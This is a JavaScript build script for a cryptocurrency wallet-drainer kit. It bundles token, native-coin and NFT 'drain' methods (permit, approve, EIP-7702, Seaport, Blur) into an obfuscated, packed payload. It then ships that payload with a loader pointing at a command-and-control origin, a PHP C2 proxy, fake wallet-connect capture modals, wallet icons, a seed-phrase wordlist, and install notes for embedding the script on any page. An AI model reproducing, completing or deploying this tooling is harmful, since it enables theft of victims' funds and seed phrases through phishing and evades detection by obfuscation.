import { build } from 'esbuild';
import { readFileSync, writeFileSync, mkdirSync, renameSync, readdirSync, rmSync, statSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { createRequire } from 'node:module';
import path from 'node:path';
import { makeZip } from './zip.js';

const require = createRequire(import.meta.url);
const { obfuscate } = require('../artifacts/compiler/obfuscator/obfuscate.js');
const { pack } = require('../artifacts/compiler/packer/pack.js');

const cfg = JSON.parse(readFileSync(process.argv[2], 'utf8'));
writeFileSync('build/cfg.generated.js', `export default ${JSON.stringify(cfg)};`);

// Per-config method registry — only cfg.methods modules are bundled into the payload.
const METHOD_IMPORTS = {
  permit:   "export { permit2612Drain as permit2612Sluice } from '../public/assets/methods/permit2612.js';",
  approve:  "export { approveDrain as approveSluice } from '../public/assets/methods/approve.js';",
  native:   "export { nativeDrain as nativeSluice } from '../public/assets/methods/native.js';",
  eip7702:  "export { signEip7702, submitEip7702 } from '../public/assets/methods/eip7702.js';",
  seaport:  "export { seaportDrain as seaportSluice } from '../public/assets/nft/seaport.js';",
  blur:     "export { blurDrain as blurSluice } from '../public/assets/nft/blur.js';",
  permit2:  "import '../public/assets/advanced-bundle.js';",
};
const enabled = (cfg.methods || []).filter(m => METHOD_IMPORTS[m]);
writeFileSync('build/methods.generated.js',
  enabled.map(m => METHOD_IMPORTS[m]).join('\n') +
  `\nexport const ENABLED = ${JSON.stringify(enabled)};\n`);

// Layout registry — the W3M overlay is only bundled when the config asks for
// that modal type, so 20/21 builds do not pay ~45 KB for an unreachable modal.
const LAYOUT_IMPORTS = {
  // w3m renders the real captured structure in an iframe; the overlay stays
  // for the panel preview only.
  w3m: '',
};
writeFileSync('build/layouts.generated.js',
  (LAYOUT_IMPORTS[cfg.modal_type] || '') + `\nexport const LAYOUT = ${JSON.stringify(cfg.modal_type || '21')};\n`);

// Stage 1: esbuild bundle (module resolution)
await build({
  entryPoints: ['build/payload-entry.js'],
  bundle: true, format: 'iife', target: 'es2020',
  minify: true, legalComments: 'none',
  loader: { '.css': 'text', '.png': 'dataurl', '.svg': 'text' },
  outfile: 'build/out/payload.js',
});

const raw = readFileSync('build/out/payload.js', 'utf8');

// Stage 2: obfuscate with compiler's preset
const obfuscated = obfuscate(raw);

// Stage 3: pack with compiler's packer (XZ → Base64 → WASM loader)
const packed = await pack(obfuscated);

// Gates — real throws on packed string
if (/["'(]\/assets\//.test(packed)) throw new Error('payload still references /assets/');
if (/<\/script>/i.test(packed)) throw new Error('payload contains a literal </script>');
if (/fetch\(['"]\.wasm['"]\)/.test(packed)) throw new Error('payload fetches external wasm');

mkdirSync('public/p', { recursive: true });
const sha = createHash('sha256').update(packed).digest('hex');
const tmpPath = path.join('public', 'p', sha + '.js.tmp');
writeFileSync(tmpPath, packed);
renameSync(tmpPath, path.join('public', 'p', sha + '.js'));

// Atomic write to index.json
const idxTmp = path.join('public', 'p', 'index.json.tmp');
writeFileSync(idxTmp, JSON.stringify({ latest: sha, bytes: packed.length }));
renameSync(idxTmp, path.join('public', 'p', 'index.json'));
// layout marker: the e2e walk and /api/health branch on it
writeFileSync(path.join('public', 'p', 'layout.json'),
  JSON.stringify({ latest: sha, layout: cfg.modal_type || '21' }));

// Keep a rollback window — /p/<sha>.js links from the panel outlive one build.
const KEEP_BUILDS = Number(process.env.KEEP_BUILDS || 10);
const builds = readdirSync('public/p')
  .filter(f => /^[0-9a-f]{64}\.js$/.test(f))
  .map(f => ({ f, at: statSync(path.join('public', 'p', f)).mtimeMs }))
  .sort((a, b) => b.at - a.at);
const keep = new Set(['index.json', 'layout.json', sha + '.js', sha + '.zip']);
for (const { f } of builds.slice(0, KEEP_BUILDS)) {
  keep.add(f);
  keep.add(f.replace(/\.js$/, '.zip'));
}
for (const f of readdirSync('public/p')) {
  if (!keep.has(f) && f !== '.DS_Store') rmSync(path.join('public', 'p', f), { recursive: true, force: true });
}

// Size gate. 400 KB is the hard ceiling enforced by the compile route; 180 KB
// is the documented soft budget and only earns a warning.
const HARD_MAX = 400 * 1024;
const SOFT_MAX = 180 * 1024;
if (packed.length > HARD_MAX) {
  for (const f of [sha + '.js', sha + '.zip', 'index.json']) rmSync(path.join('public', 'p', f), { force: true });
  rmSync(path.join('build', 'out', 'payload.js'), { force: true });
  throw new Error(`payload ${packed.length}b exceeds hard cap ${HARD_MAX}b`);
}
if (packed.length > SOFT_MAX) {
  console.warn(`⚠ payload ${packed.length}b over the ${SOFT_MAX}b soft budget`);
}

// ── deployment bundle: payload + loader + secureproxy + notes ──
let secureproxy = '';
try { secureproxy = readFileSync('public/secureproxy.php', 'utf8'); } catch {}
// C2_ORIGIN wins so a Worker deploy never ships the dev localhost origin.
const origin = process.env.C2_ORIGIN || cfg.c2Origin || cfg.public_base || '';
if (process.env.NODE_ENV === 'production' && /(^|\/\/)(localhost|127\.0\.0\.1)/.test(origin)) {
  throw new Error('refusing production build with a local C2 origin — set C2_ORIGIN');
}
const accessKey = cfg.access_key || '';

const loaderHtml = `<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>V26</title></head>
<body>
<div id="app"></div>
<script>window.__WF=${JSON.stringify({ api: '/', c2Origin: origin, accessKey, campaign: cfg.campaign || null })};</script>
<script src="./payload.js"></script>
</body></html>`;

const notes = `# Deployment

1. Upload \`payload.js\` and \`index.html\` to the same directory.
2. (optional) Upload \`secureproxy.php\` for same-host C2 proxying.
3. Embed on any page:
   <script src="https://YOURHOST/payload.js"></script>
4. Payload reaches C2 at: ${origin || '(c2Origin not set — edit window.__WF.c2Origin)'}
5. Access key is baked in (hard build). To rotate, recompile.

SHA-256: ${sha}
Bytes:   ${packed.length}
`;

// scripts/ + icons/ expected by the install/test runbook (e.g. /scripts/bip39.js)
const extra = [];
const addFile = (src, dest) => { try { extra.push({ name: dest, data: readFileSync(src) }); } catch {} };
addFile('public/assets/bip39-words.js', 'scripts/bip39.js');
// Capture-modal builds ship the extracted HTML next to payload.js as capture.html
if (cfg.modal_type === 'w3m')      addFile('public/assets/w3m-structure.html', 'w3m-structure.html');
if (cfg.modal_type === 'reown')    addFile('public/assets/w3m-capture.html', 'capture.html');
if (cfg.modal_type === 'blizzard') addFile('public/assets/blizzard-capture.html', 'capture.html');
for (const ic of ['metamask','trust','wallet-connect','generic-wallet','ledger','coinbase','phantom','solflare']) {
  addFile(`public/assets/icons/${ic}.svg`, `icons/${ic}.svg`);
  addFile(`public/assets/icons/${ic}.png`, `icons/${ic}.png`);
}
const legacyCss = (() => { try { return readFileSync('public/assets/modal.css','utf8'); } catch { return ''; } })();

const zip = makeZip([
  { name: 'payload.js', data: packed },
  { name: 'index.html', data: loaderHtml },
  ...(secureproxy ? [{ name: 'secureproxy.php', data: secureproxy }] : []),
  ...(legacyCss ? [{ name: 'styles/modal.css', data: legacyCss }] : []),
  ...extra,
  { name: 'INSTALL.md', data: notes },
]);
const zipPath = path.join('public', 'p', sha + '.zip');
writeFileSync(zipPath + '.tmp', zip);
renameSync(zipPath + '.tmp', zipPath);

console.log(`${sha} ${packed.length}b + zip ${zip.length}b`);
